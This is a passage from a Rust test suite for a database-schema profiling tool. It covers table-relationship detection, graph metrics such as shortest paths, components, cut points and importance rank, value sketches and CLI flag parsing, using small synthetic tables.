        ("solo", vec![rel_col("note", "String", &["x"])]),
    ]);
    assert!(shortest_path(&graph, "a", "solo").is_none());
    assert!(shortest_path(&graph, "nope", "a").is_none());
    assert!(shortest_path(&graph, "a", "nope").is_none());
    // Same table is a zero-hop path at the primitive level (the CLI
    // itself rejects it as a usage error before ever calling this).
    assert_eq!(shortest_path(&graph, "a", "a"), Some(vec![]));
}

#[test]
fn graph_components_group_linked_tables_and_isolate_the_rest() {
    let graph = graph_tables(&[
        ("a", vec![rel_col("id", "i64", &["1"])]),
        ("b", vec![rel_col("id", "i64", &["1"])]),
        ("c", vec![rel_col("key", "String", &["k"])]),
        ("d", vec![rel_col("key", "String", &["k"])]),
        ("solo", vec![rel_col("note", "String", &["x"])]),
    ]);
    let components = connected_components(&graph);
    assert_eq!(components.len(), 3);
    assert_eq!(components[0], vec!["a".to_string(), "b".to_string()]);
    assert_eq!(components[1], vec!["c".to_string(), "d".to_string()]);
    assert_eq!(components[2], vec!["solo".to_string()]);
    assert_eq!(community_of(&graph, "a"), 0);
    assert_eq!(community_of(&graph, "d"), 1);
    assert_eq!(community_of(&graph, "solo"), 2);
}

#[test]
fn graph_link_table_has_the_highest_degree() {
    let graph = graph_tables(&[
        ("authors", vec![rel_col("author_id", "i64", &["1", "2"])]),
        (
            "books",
            vec![
                rel_col("author_id", "i64", &["1"]),
                rel_col("publisher_id", "i64", &["9"]),
            ],
        ),
        ("publishers", vec![rel_col("publisher_id", "i64", &["9"])]),
    ]);
    let degree = |t: &str| incident_edges(&graph, t).len();
    assert_eq!(degree("books"), 2);
    assert_eq!(degree("authors"), 1);
    assert_eq!(degree("publishers"), 1);
    assert!(incident_edges(&graph, "missing").is_empty());
}

#[test]
fn graph_resolve_column_accepts_qualified_dotted_and_unique_bare_names() {
    let tables = rel_tables(&[
        (
            "users",
            vec![
                rel_col("id", "i64", &["1"]),
                rel_col("meta.score", "f64", &["2.5"]),
            ],
        ),
        ("orders", vec![rel_col("user_id", "i64", &["1"])]),
    ]);
    assert_eq!(
        resolve_graph_column(&tables, "users.id").unwrap(),
        ("users".to_string(), 0)
    );
    // Flattened dotted names work: the table is everything before the
    // first dot, the column everything after it.
    assert_eq!(
        resolve_graph_column(&tables, "users.meta.score").unwrap(),
        ("users".to_string(), 1)
    );
    // Bare names work exactly when unique across every table.
    assert_eq!(
        resolve_graph_column(&tables, "user_id").unwrap(),
        ("orders".to_string(), 0)
    );
}

#[test]
fn graph_resolve_column_rejects_unknown_and_ambiguous_names_actionably() {
    let tables = rel_tables(&[
        ("users", vec![rel_col("id", "i64", &["1"])]),
        ("orders", vec![rel_col("id", "i64", &["1"])]),
    ]);
    let err = resolve_graph_column(&tables, "missing.id").unwrap_err();
    assert!(err.to_string().contains("unknown table"));
    let err = resolve_graph_column(&tables, "users.missing").unwrap_err();
    assert!(err.to_string().contains("no column"));
    let err = resolve_graph_column(&tables, "id").unwrap_err();
    let msg = err.to_string();
    assert!(msg.contains("several tables"), "got: {msg}");
    assert!(
        msg.contains("users.id") && msg.contains("orders.id"),
        "got: {msg}"
    );
    let err = resolve_graph_column(&tables, "nope").unwrap_err();
    assert!(err.to_string().contains("no column named"), "got: {err}");
}

#[test]
fn graph_name_listings_cap_at_ten_with_a_count() {
    assert_eq!(capped_name_list(vec!["b", "a"]), "a, b");
    let many: Vec<String> = (0..15).map(|i| format!("t{i:02}")).collect();
    let listed = capped_name_list(many.iter().map(String::as_str).collect());
    assert!(listed.starts_with("t00, t01"), "got: {listed}");
    assert!(listed.ends_with("+5 more"), "got: {listed}");
    // The ambiguous-column error itself stays bounded: 12 tables
    // sharing one column name list 10 candidates, not 12.
    let names: Vec<String> = (0..12).map(|i| format!("t{i:02}")).collect();
    let entries: Vec<(&str, Vec<ColumnProfile>)> = names
        .iter()
        .map(|n| (n.as_str(), vec![rel_col("id", "i64", &["1"])]))
        .collect();
    let tables = rel_tables(&entries);
    let err = resolve_graph_column(&tables, "id").unwrap_err();
    let msg = err.to_string();
    assert!(msg.ends_with("+2 more"), "got: {msg}");
    assert!(!msg.contains("t11.id"), "got: {msg}");
}

#[test]
fn graph_column_from_json_keeps_notes_and_tolerates_sparse_objects() {
    let v = json_support::from_str(
            r#"{"name": "zip_code", "ideal_type": "String", "notes": "leading zeros", "unknown_future_key": 1}"#,
        )
        .unwrap();
    let col = graph_column_from_json_owned(v).unwrap();
    assert_eq!(col.name, "zip_code");
    assert_eq!(col.ideal_type, "String");
    assert_eq!(col.notes, "leading zeros");
    assert!(col.sample_values.is_empty());
    assert_eq!(col.row_count, 0);
    let v = json_support::from_str(r#"{"ideal_type": "i64"}"#).unwrap();
    // No name: parses fine with an empty one - the loader, not the
    // parser, decides nameless columns are skipped, never fatal.
    let col = graph_column_from_json_owned(v).unwrap();
    assert!(col.name.is_empty());
}

fn graph_raw_args(flags: &[&str]) -> Vec<String> {
    let mut raw = vec!["input.csv".to_string(), "col".to_string()];
    raw.extend(flags.iter().map(|s| s.to_string()));
    raw
}

#[test]
fn graph_samples_flag_defaults_parses_and_rejects() {
    let args = parse_graph_args(&graph_raw_args(&[]), EXPLAIN_HELP_TEXT).unwrap();
    assert_eq!(args.samples, None);
    let args = parse_graph_args(&graph_raw_args(&["--samples", "50"]), EXPLAIN_HELP_TEXT).unwrap();
    assert_eq!(args.samples, Some(50));
    let args = parse_graph_args(&graph_raw_args(&["--samples=10"]), EXPLAIN_HELP_TEXT).unwrap();
    assert_eq!(args.samples, Some(10));
    assert!(parse_graph_args(&graph_raw_args(&["--samples", "abc"]), EXPLAIN_HELP_TEXT).is_err());
    assert!(parse_graph_args(&graph_raw_args(&["--samples", "0"]), EXPLAIN_HELP_TEXT).is_err());
    assert!(parse_graph_args(&graph_raw_args(&["--samples"]), EXPLAIN_HELP_TEXT).is_err());
}

/// A graph from bare edges `(a, b, oriented)`: an oriented edge reads
/// `a` references `b`. Every edge is a probability-1 bridge on `id`.
fn synth_graph(tables: &[&str], edges: &[(&str, &str, bool)]) -> TableGraph {
    let relationships: Vec<Relationship> = edges
        .iter()
        .map(|&(a, b, oriented)| Relationship {
            from_table: a.to_string(),
            from_column: format!("{b}_id"),
            to_table: b.to_string(),
            to_column: "id".to_string(),
            confidence: Confidence::Probable,
            reference: oriented.then(|| Reference {
                referencing_table: a.to_string(),
                referencing_column: format!("{b}_id"),
                referenced_table: b.to_string(),
                referenced_column: "id".to_string(),
            }),
            context: EdgeContext::Bridge,
            evidence: Vec::new(),
            reason: String::new(),
            score: 0.0,
            probability: 1.0,
            features: EdgeFeatures::default(),
        })
        .collect();
    let mut adj: BTreeMap<String, BTreeMap<String, Vec<usize>>> = tables
        .iter()
        .map(|t| (t.to_string(), BTreeMap::new()))
        .collect();
    for (i, rel) in relationships.iter().enumerate() {
        adj.get_mut(&rel.from_table)
            .unwrap()
            .entry(rel.to_table.clone())
            .or_default()
            .push(i);
        adj.get_mut(&rel.to_table)
            .unwrap()
            .entry(rel.from_table.clone())
            .or_default()
            .push(i);
    }
    let mut names: Vec<String> = tables.iter().map(|t| t.to_string()).collect();
    names.sort();
    TableGraph {
        tables: names,
        adj,
        relationships,
    }
}

fn metric<'a>(graph: &'a TableGraph, values: &'a [f64], table: &str) -> f64 {
    values[graph.tables.iter().position(|t| t == table).unwrap()]
}

#[test]
fn graph_reference_rank_follows_references_transitively() {
    // A snowflake: two facts reference customer, customer references
    // address, address references country. Each dimension has the
    // same single inbound link from below it, but rank accumulates.
    let graph = synth_graph(
        &["orders", "invoices", "customer", "address", "country"],
        &[
            ("orders", "customer", true),
            ("invoices", "customer", true),
            ("customer", "address", true),
            ("address", "country", true),
        ],
    );
    let rank = table_importance(&graph);
    let r = |t| metric(&graph, &rank, t);
    assert!(r("country") > r("address"));
    assert!(r("address") > r("customer"));
    assert!(r("customer") > r("orders"));
    assert!((r("orders") - r("invoices")).abs() < 1e-9);
    // Scaled so the average is 1.0.
    assert!((rank.iter().sum::<f64>() - 5.0).abs() < 1e-6);
    // No bridges at all: every table scores exactly average.
    let flat = table_importance(&synth_graph(&["a", "b"], &[]));
    assert!(flat.iter().all(|v| (v - 1.0).abs() < 1e-9));
}

#[test]
fn graph_subject_areas_split_two_dense_clusters_joined_by_one_link() {
    // Two triangles joined by a single edge c-d: one component, two
    // areas; a disconnected pair is its own area.
    let graph = synth_graph(
        &["a", "b", "c", "d", "e", "f", "x", "y"],
        &[
            ("a", "b", false),
            ("b", "c", false),
            ("a", "c", false),
            ("d", "e", false),
            ("e", "f", false),
            ("d", "f", false),
            ("c", "d", false),
            ("x", "y", false),
        ],
    );
    let area = subject_areas(&graph);
    let at = |t: &str| area[graph.tables.iter().position(|n| n == t).unwrap()];
    assert_eq!(at("a"), at("b"));
    assert_eq!(at("a"), at("c"));
    assert_eq!(at("d"), at("e"));
    assert_eq!(at("d"), at("f"));
    assert_ne!(at("a"), at("d"));
    assert_eq!(at("x"), at("y"));
    assert_ne!(at("x"), at("a"));
    assert_ne!(at("x"), at("d"));
    // Numbered largest first; the pair comes last.
    assert_eq!(at("x"), 2);
    // Hub naming: the member with the most links inside its area.
    let metrics = GraphMetrics::compute(&graph);
    assert!(["a", "b", "c"].contains(&metrics.area_lead(&graph, at("a")).as_str()));
}

#[test]
fn graph_articulation_tables_are_the_cut_points() {
    // A chain a-b-c plus a triangle c-d-e: b and c are cut points; a
    // triangle member other than c is not, nor is an isolated table.
    let graph = synth_graph(
        &["a", "b", "c", "d", "e", "z"],
        &[
            ("a", "b", true),
            ("b", "c", true),
            ("c", "d", false),
            ("d", "e", false),
            ("c", "e", false),
        ],
    );
    let cut = articulation_tables(&graph);
    assert_eq!(
        cut.into_iter().collect::<Vec<_>>(),
        vec!["b".to_string(), "c".to_string()]
    );
}

#[test]
fn graph_triangle_through_a_hub_is_relabelled_shared_reference() {
    // trip.station_id references station and status.station_id; status
    // references station too. The trip -> status hop is derived.
    let entries = [
        (
            "station",
            vec![
                rel_col("id", "i64", &["1", "2", "3"]),
                rel_col("name", "String", &["x", "y", "z"]),
            ],
        ),
        (
            "status",
            vec![
                rel_col("station_id", "i64", &["1", "2"]),
                rel_col("bikes", "i64", &["4", "5"]),
            ],
        ),
        (
            "trip",
            vec![
                rel_col("id", "i64", &["7", "8"]),
                rel_col("station_id", "i64", &["1", "3"]),
            ],
        ),
    ];
    let tables = rel_tables(&entries);
    let rels = detect_relationships(&tables);
    let find = |a: &str, b: &str| {
        rels.iter()
            .find(|r| {
                (r.from_table == a && r.to_table == b) || (r.from_table == b && r.to_table == a)
            })
            .unwrap_or_else(|| panic!("no {a}-{b} edge"))
    };
    assert_eq!(find("station", "trip").context, EdgeContext::Bridge);
    assert_eq!(find("station", "status").context, EdgeContext::Bridge);
    let derived = find("status", "trip");
    assert_eq!(derived.context, EdgeContext::SharedReference);
    assert!(
        derived
            .evidence
            .iter()
            .any(|e| e.contains("derived through that hub")),
        "{:?}",
        derived.evidence
    );
}

#[test]
fn graph_community_label_names_the_hub_or_the_singleton() {
    let entries = [
        ("authors", vec![rel_col("author_id", "i64", &["1", "2"])]),
        (
            "books",
            vec![
                rel_col("author_id", "i64", &["1"]),
                rel_col("publisher_id", "i64", &["9"]),
            ],
        ),
        ("publishers", vec![rel_col("publisher_id", "i64", &["9"])]),
        ("audit", vec![rel_col("note", "String", &["x"])]),
    ];
    let tables = rel_tables(&entries);
    let graph = build_table_graph(&tables);
    assert_eq!(
        community_label(&graph, "authors", &tables),
        "books-centered"
    );
    assert_eq!(community_label(&graph, "books", &tables), "books-centered");
    // A singleton's label is itself - there is no hub to name.
    assert_eq!(community_label(&graph, "audit", &tables), "audit");
}

#[test]
fn graph_community_label_falls_back_to_schema_when_every_edge_is_duplicate() {
    // Three exact-schema copies (versioned exports, or - the real
    // motivating case - many profiled PDFs that all share one fixed
    // page_number/text schema): every edge among them is
    // `DuplicateSchema`, so there is no real hub to crown. The label
    // should disclose the shared columns instead of naming an
    // arbitrary member "-centered".
    let entries = [
        (
            "v1",
            vec![
                rel_col("id", "i64", &["1", "2"]),
                rel_col("text", "String", &["a", "b"]),
            ],
        ),
        (
            "v2",
            vec![
                rel_col("id", "i64", &["1", "2"]),
                rel_col("text", "String", &["a", "b"]),
            ],
        ),
        (
            "v3",
            vec![
                rel_col("id", "i64", &["1", "2"]),
                rel_col("text", "String", &["a", "b"]),
            ],
        ),
    ];
    let tables = rel_tables(&entries);
    let graph = build_table_graph(&tables);
    for name in ["v1", "v2", "v3"] {
        assert_eq!(
            bridge_degree(&graph, name),
            0,
            "no genuine bridge in {name}"
        );
        assert_eq!(
            community_label(&graph, name, &tables),
            "duplicate schema: id, text"
        );
    }
}

#[test]
fn graph_table_similarity_is_jaccard_over_canon_names() {
    let cols = |names: &[&str]| {
        names
            .iter()
            .map(|n| rel_col(n, "String", &["x"]))
            .collect::<Vec<_>>()
    };
    // Identical schemas: 1.0. Disjoint: 0.0. Two of four shared: 0.5.
    assert_eq!(
        table_name_similarity(&cols(&["a", "b"]), &cols(&["a", "b"])),
        1.0
    );
    assert_eq!(
        table_name_similarity(&cols(&["a", "b"]), &cols(&["c", "d"])),
        0.0
    );
    assert_eq!(
        table_name_similarity(&cols(&["a", "b", "c"]), &cols(&["b", "c", "d"])),
        0.5
    );
    // Canonicalization counts: userId and user_id are the same name.
    assert_eq!(
        table_name_similarity(&cols(&["userId"]), &cols(&["user_id"])),
        1.0
    );
    // No columns on both sides is 0.0, not vacuous 1.0 - two empty
    // tables must never read as duplicates of each other.
    assert_eq!(table_name_similarity(&[], &[]), 0.0);
}

#[test]
fn graph_similar_tables_reports_and_buckets_pairs() {
    let tables = rel_tables(&[
        (
            "v1",
            vec![rel_col("a", "i64", &["1"]), rel_col("b", "i64", &["2"])],
        ),
        (
            "v2",
            vec![rel_col("a", "i64", &["1"]), rel_col("b", "i64", &["2"])],
        ),
        (
            "other",
            vec![
                rel_col("a", "i64", &["1"]),
                rel_col("b", "i64", &["2"]),
                rel_col("z", "i64", &["9"]),
            ],
        ),
    ]);
    let pairs = similar_tables(&tables);
    // v1/v2 identical (1.0, duplicate); their schema shares 2 of 3
    // names with other (0.667, overlapping) - reported once, through
    // v1, the schema's first table. Sorted by similarity.
    assert_eq!(pairs.len(), 2);
    assert_eq!(pairs[0].0, "v1");
    assert_eq!(pairs[0].1, "v2");
    assert_eq!(pairs[0].2, 1.0);
    assert!(pairs[0].3);
    assert_eq!((pairs[1].0.as_str(), pairs[1].1.as_str()), ("other", "v1"));
    assert!(!pairs[1].3);
}

#[test]
fn graph_duplicate_pair_edges_read_duplicate_schema() {
    // v1/v2 are column-identical (similarity 1.0): every edge between
    // them reads duplicate_schema. `widgets` shares its own key with
    // each - same exact-name rule, but a 0.2-similarity pair, so those
    // edges stay honest bridges.
    let quad = || {
        ["widget_id", "b", "c", "d"]
            .iter()
            .map(|n| rel_col(n, "i64", &["1"]))
            .collect::<Vec<_>>()
    };
    let tables = rel_tables(&[
        ("v1", quad()),
        ("v2", quad()),
        (
            "widgets",
            vec![
                rel_col("widget_id", "i64", &["1"]),
                rel_col("zzz", "String", &["q"]),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    let dup_edges: Vec<&Relationship> = edges
        .iter()
        .filter(|e| {
            (e.from_table == "v1" || e.to_table == "v1")
                && (e.from_table == "v2" || e.to_table == "v2")
        })
        .collect();
    assert_eq!(dup_edges.len(), 4);
    assert!(
        dup_edges
            .iter()
            .all(|e| e.context == EdgeContext::DuplicateSchema)
    );
    let bridge_edges: Vec<&Relationship> = edges
        .iter()
        .filter(|e| e.from_table == "widgets" || e.to_table == "widgets")
        .collect();
    assert_eq!(bridge_edges.len(), 2);
    assert!(
        bridge_edges
            .iter()
            .all(|e| e.context == EdgeContext::Bridge)
    );
}

#[test]
fn graph_table_rows_reads_the_first_column_and_admits_unknown() {
    let mut tables = rel_tables(&[(
        "t",
        vec![
            rel_col("a", "i64", &["1", "2"]),
            rel_col("b", "String", &["x", "y"]),
        ],
    )]);
    // The first column carries the table total (the documented
    // convention), even when a later column says otherwise.
    tables.get_mut("t").expect("t")[0].row_count = 42;
    tables.get_mut("t").expect("t")[1].row_count = 7;
    assert_eq!(table_rows(&tables, "t"), Some(42));
    // A genuinely zero-column table has no count to read - unknown,
    // not zero.
    tables.insert("empty".to_string(), Vec::new());
    assert_eq!(table_rows(&tables, "empty"), None);
    assert_eq!(table_rows(&tables, "missing"), None);
}

// `detect_relationships` - cross-table join candidates. A column is
// built with just the fields detection reads (name, ideal_type,
// sample_values); everything else rides `Default`, the same additive
// pattern `numeric_stats` itself established.
fn rel_col(name: &str, ideal: &str, samples: &[&str]) -> ColumnProfile {
    ColumnProfile {
        name: name.to_string(),
        ideal_type: ideal.to_string(),
        sample_values: samples.iter().map(|s| s.to_string()).collect(),
        ..Default::default()
    }
}

fn rel_tables(entries: &[(&str, Vec<ColumnProfile>)]) -> BTreeMap<String, Vec<ColumnProfile>> {
    entries
        .iter()
        .map(|(t, cols)| (t.to_string(), cols.clone()))
        .collect()
}

fn rel_edge<'a>(edges: &'a [Relationship], from: &str, to: &str) -> &'a Relationship {
    edges
        .iter()
        .find(|e| {
            (e.from_table == from || e.to_table == from)
                && (e.from_column == to || e.to_column == to)
        })
        .unwrap_or_else(|| panic!("no edge involving table {from} column {to}"))
}

#[test]
fn relationships_canon_name_normalizes_separators_and_camel_case() {
    assert_eq!(canon_name("user_id"), "user_id");
    assert_eq!(canon_name("userId"), "user_id");
    assert_eq!(canon_name("User-ID"), "user_id");
    assert_eq!(canon_name("userID"), "user_id");
    assert_eq!(canon_name("ID"), "id");
    assert_eq!(canon_name("  padded  "), "padded");
}

fn sketched(name: &str, ideal: &str, values: &[String]) -> ColumnProfile {
    let mut sketch = ValueSketch::default();
    for v in values {
        sketch.push(v);
    }
    ColumnProfile {
        name: name.to_string(),
        ideal_type: ideal.to_string(),
        sample_values: values.iter().take(3).cloned().collect(),
        value_sketch: Some(sketch),
        temporal_format: None,
        ..Default::default()
    }
}

fn strs(it: impl Iterator<Item = String>) -> Vec<String> {
    it.collect()
}

#[test]
fn value_sketch_is_exact_below_k_and_bounded_above_it() {
    let mut s = ValueSketch::default();
    for round in 0..2 {
        for i in 0..50 {
            s.push(&format!("v{i}"));
        }
        assert_eq!(s.distinct(), 50.0);
        assert_eq!(s.looks_unique(), round == 0);
    }
    assert_eq!(s.count, 100);
    let mut big = ValueSketch::default();
    for i in 0..20_000 {
        big.push(&i.to_string());
    }
    assert_eq!(big.hashes.len(), VALUE_SKETCH_K);
    assert!(big.hashes.windows(2).all(|w| w[0] < w[1]));
    let d = big.distinct();
    assert!((15_000.0..25_000.0).contains(&d), "{d}");
    assert!(big.looks_unique());
    // Blank values are not values.
    let mut blank = ValueSketch::default();
    blank.push("  ");
    assert_eq!(blank.count, 0);
}

#[test]
fn value_sketch_measures_containment_both_exactly_and_estimated() {
    let sk = |r: std::ops::Range<u32>| {
        let mut s = ValueSketch::default();
        for i in r {
            s.push(&format!("K{i}"));
        }
        s
    };
    // Small referencing side, large referenced side: estimated.
    let (f, seen) = sk(0..300).contained_in(&sk(0..5000)).unwrap();
    assert!(f >= 0.99 && seen > 0, "{f}");
    let (f, _) = sk(4000..6000).contained_in(&sk(0..5000)).unwrap();
    assert!((0.3..0.7).contains(&f), "{f}");
    // Both below k: exact.
    let (f, seen) = sk(0..10).contained_in(&sk(5..20)).unwrap();
    assert_eq!((f, seen), (0.5, 10));
    assert!(ValueSketch::default().contained_in(&sk(0..3)).is_none());
}

#[test]
fn value_sketch_round_trips_and_rejects_malformed_json() {
    let mut s = ValueSketch::default();
    for i in 0..500 {
        s.push(&format!("x{i}"));
    }
    let back = ValueSketch::from_json(&s.to_json()).unwrap();
    assert_eq!(back, s);
    for bad in [
        json!({"count": 3, "hashes": "abc"}),
        json!({"count": 3, "hashes": "zzzzzzzz"}),
        json!({"count": 3, "hashes": "0000000200000001"}),
        json!({"hashes": "00000001"}),
        json!("00000001"),
    ] {
        assert!(ValueSketch::from_json(&bad).is_none(), "{bad}");
    }
}

#[test]
fn edge_probability_orders_the_name_levels_and_weighs_values() {
    let base = EdgeFeatures {
        exact_name: true,
        oriented: true,
        lead_key: true,
        key_marker: true,
        same_type: true,
        ..Default::default()
    };
    let owned = edge_probability(&base);
    let plain = edge_probability(&EdgeFeatures {
        oriented: false,
        lead_key: false,
        ..base
    });
    assert!(owned > 0.9 && plain < FS_THRESHOLD, "{owned} {plain}");
    let shared = edge_probability(&EdgeFeatures {
        shared_values: Some(true),
        contained: Some(true),
        ..base
    });
    let disjoint = edge_probability(&EdgeFeatures {
        shared_values: Some(false),
        ..base
    });
    assert!(disjoint < owned && owned < shared);
    // No evidence either way leaves the prior.
    let unknown = EdgeFeatures {
        identifier: true,
        same_type: true,
        key_marker: true,
        ..Default::default()
    };
    assert_eq!(unknown.name_level(), "identifier");
    let p = edge_probability(&unknown);
    assert!((p - FS_PRIOR).abs() < 0.05, "{p}");
}

#[test]
fn relationships_values_alone_discover_a_text_code_reference() {
    let codes = strs(["UPS", "DHL", "FEDEX", "TNT"].iter().map(|s| s.to_string()));
    let used = strs(
        ["DHL", "UPS", "UPS", "DHL", "TNT"]
            .iter()
            .map(|s| s.to_string()),
    );
    let tables = rel_tables(&[
        (
            "carriers",
            vec![
                sketched("code", "String", &codes),
                rel_col("name", "String", &["x"]),
            ],
        ),
        (
            "shipments",
            vec![
                sketched("shipment_no", "i64", &strs((1..6).map(|i| i.to_string()))),
                sketched("carrier", "String", &used),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    let e = rel_edge(&edges, "shipments", "carrier");
    assert_eq!(e.confidence, Confidence::Discovered);
    let r = e.reference.as_ref().unwrap();
    assert_eq!(
        (r.referencing_table.as_str(), r.referenced_column.as_str()),
        ("shipments", "code")
    );
    assert!(e.evidence[0].starts_with("values match: 100%"));
    assert!(e.probability >= FS_THRESHOLD);
}

#[test]
fn relationships_integer_ranges_alone_are_not_proposed() {
    // `length` 46..185 sits inside `actor_id` 1..200 (Sakila): a range
    // coincidence, not a key. Integers need the name to abbreviate the
    // table before values alone propose them.
    let tables = rel_tables(&[
        (
            "actor",
            vec![sketched(
                "actor_id",
                "i64",
                &strs((1..201).map(|i| i.to_string())),
            )],
        ),
        (
            "film",
            vec![
                sketched("film_id", "i64", &strs((1..1001).map(|i| i.to_string()))),
                sketched(
                    "length",
                    "i64",
                    &strs((0..300).map(|i| (46 + i % 140).to_string())),
                ),
            ],
        ),
    ]);
    assert!(
        detect_relationships_scored(&tables, true)
            .iter()
            .all(|e| e.from_column != "length" && e.to_column != "length")
    );
    // ...unless it does: ShipVia holds Shippers' ids.
    let tables = rel_tables(&[
        (
            "shippers",
            vec![sketched(
                "ShipperID",
                "i64",
                &strs((1..4).map(|i| i.to_string())),
            )],
        ),
        (
            "orders",
            vec![
                sketched(
                    "OrderID",
                    "i64",
                    &strs((10_000..10_040).map(|i| i.to_string())),
                ),
                sketched(
                    "ShipVia",
                    "i64",
                    &strs((0..40).map(|i| (1 + i % 3).to_string())),
                ),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    let e = rel_edge(&edges, "orders", "ShipVia");
    assert_eq!(e.confidence, Confidence::Discovered);
    assert!(e.evidence.iter().any(|x| x.contains("abbreviates")));
}

#[test]
fn relationships_values_never_orient_siblings_of_an_owned_key() {
    // film_category.film_id is unique and holds every film_actor.film_id,
    // but both reference `film`: the values must not make one the other's
    // owner, or the hub disappears.
    let ids = strs((1..51).map(|i| i.to_string()));
    let some = strs((1..51).map(|i| (1 + i % 20).to_string()));
    let tables = rel_tables(&[
        (
            "film",
            vec![
                sketched("film_id", "i64", &ids),
                rel_col("title", "String", &["x"]),
            ],
        ),
        (
            "film_category",
            vec![
                sketched("film_id", "i64", &ids),
                rel_col("genre", "String", &["y"]),
            ],
        ),
        (
            "film_actor",
            vec![
                sketched("actor_id", "i64", &ids),
                sketched("film_id", "i64", &some),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    let sibling = edges
        .iter()
        .find(|e| e.from_table == "film_actor" && e.to_table == "film_category")
        .expect("sibling link kept");
    assert_eq!(sibling.context, EdgeContext::SharedReference);
    assert!(sibling.reference.is_none());
}

#[test]
fn relationships_declared_keys_are_edges_with_probability_one() {
    let mut opened_by = rel_col("opened_by", "i64", &["2"]);
    opened_by.references.push(ColumnRef {
        table: "staff".into(),
        column: "id".into(),
        composite: Vec::new(),
    });
    let mut manager = rel_col("manager", "i64", &["1"]);
    manager.references.push(ColumnRef {
        table: "staff".into(),
        column: "id".into(),
        composite: Vec::new(),
    });
    let mut dangling = rel_col("legacy", "i64", &["1"]);
    dangling.references.push(ColumnRef {
        table: "gone".into(),
        column: "id".into(),
        composite: Vec::new(),
    });
    let tables = rel_tables(&[
        ("staff", vec![rel_col("id", "i64", &["1", "2"]), manager]),
        (
            "tickets",
            vec![rel_col("ticket_no", "i64", &["10"]), opened_by, dangling],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(
        edges.len(),
        1,
        "self-reference and dangling key add nothing"
    );
    let e = &edges[0];
    assert_eq!(e.confidence, Confidence::Declared);
    assert_eq!(e.probability, 1.0);
    assert_eq!(
        e.reference.as_ref().unwrap().referencing_column,
        "opened_by"
    );
    assert!(e.evidence[0].starts_with("declared foreign key"));
}

#[test]
fn relationships_exact_name_and_type_is_probable() {
    let tables = rel_tables(&[
        ("users", vec![rel_col("region", "String", &["north"])]),
        (
            "orders",
            vec![rel_col("region", "String", &["north", "south"])],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].confidence, Confidence::Probable);
    assert!(edges[0].evidence.iter().any(|e| e.contains("region")));
    assert!(edges[0].reason.contains("join keys"));
}

#[test]
fn relationships_fk_pattern_users_id_to_orders_user_id() {
    let tables = rel_tables(&[
        ("users", vec![rel_col("id", "UUID", &["abc"])]),
        ("orders", vec![rel_col("user_id", "UUID", &["abc", "def"])]),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].confidence, Confidence::Probable);
    assert!(edges[0].evidence.iter().any(|e| e.contains("foreign-key")));
    // The orientation is kept, not just the fact: orders.user_id
    // (many) references users.id (one).
    let reference = edges[0]
        .reference
        .as_ref()
        .expect("fk edge has a reference");
    assert_eq!(reference.referencing_table, "orders");
    assert_eq!(reference.referencing_column, "user_id");
    assert_eq!(reference.referenced_table, "users");
    assert_eq!(reference.referenced_column, "id");
}

#[test]
fn relationships_exact_name_edge_carries_no_reference() {
    // Only the foreign-key pattern declares an orientation; an exact
    // name match is genuinely undirected.
    let tables = rel_tables(&[
        ("users", vec![rel_col("region", "String", &["north"])]),
        ("orders", vec![rel_col("region", "String", &["north"])]),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert!(edges[0].reference.is_none());
}

#[test]
fn relationships_fk_pattern_survives_combine_qualified_table_names() {
    // `--combine` qualifies as `<file>__<table>`; the stem must match
    // the table segment, not the whole qualified name.
    let tables = rel_tables(&[
        ("users__users", vec![rel_col("id", "i64", &["1"])]),
        (
            "orders__orders",
            vec![rel_col("user_id", "i64", &["1", "2"])],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].confidence, Confidence::Probable);
}

#[test]
fn relationships_same_uuid_different_names_is_probable() {
    let tables = rel_tables(&[
        ("a", vec![rel_col("owner_ref", "UUID", &["aaa"])]),
        ("b", vec![rel_col("creator", "UUID", &["bbb"])]),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].confidence, Confidence::Probable);
    assert!(edges[0].evidence.iter().any(|e| e.contains("UUID")));
}

#[test]
fn relationships_incompatible_types_never_link() {
    // Identical names are not enough when the domains cannot join -
    // an `i64` against a `String` (or `f64`, a lossy coercion) is
    // silence, not a guessed edge.
    for (t1, t2) in [("i64", "String"), ("i64", "f64"), ("bool", "String")] {
        let tables = rel_tables(&[
            ("a", vec![rel_col("id", t1, &["1"])]),
            ("b", vec![rel_col("id", t2, &["1"])]),
        ]);
        assert!(
            detect_relationships(&tables).is_empty(),
            "unexpected edge for {t1} vs {t2}"
        );
    }
}

#[test]
fn relationships_string_to_uuid_exact_name_is_probable() {
    // A UUID stored as text genuinely does join a UUID column - the
    // documented weak-compatibility rule, not a promotion.
    let tables = rel_tables(&[
        ("a", vec![rel_col("uid", "String", &["abc"])]),
        ("b", vec![rel_col("uid", "UUID", &["abc"])]),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].confidence, Confidence::Probable);
}

#[test]
fn relationships_never_link_within_one_table() {
    let tables = rel_tables(&[(
        "only",
        vec![
            rel_col("user_id", "UUID", &["abc"]),
            rel_col("user_id_copy", "UUID", &["abc"]),
        ],
    )]);
    assert!(detect_relationships(&tables).is_empty());
}

#[test]
fn relationships_skip_struct_and_pooled_arrays() {
    // `Vec<UUID>` (a pooled array), `mixed(...)` (inconsistent data),
    // and `struct` (a flattened label) are never join keys.
    for ideal in ["Vec<UUID>", "mixed(String: 1, i64: 2)", "struct"] {
        let tables = rel_tables(&[
            ("a", vec![rel_col("tags", ideal, &["x"])]),
            ("b", vec![rel_col("tags", "UUID", &["x"])]),
        ]);
        assert!(
            detect_relationships(&tables).is_empty(),
            "unexpected edge for {ideal}"
        );
    }
}

#[test]
fn relationships_sample_overlap_raises_a_weak_names_probability() {
    // `customer` beside `customer_id`: similar names either way; a
    // shared sample makes the same link more likely.
    let tables = rel_tables(&[
        ("a", vec![rel_col("customer", "String", &["acme"])]),
        (
            "b",
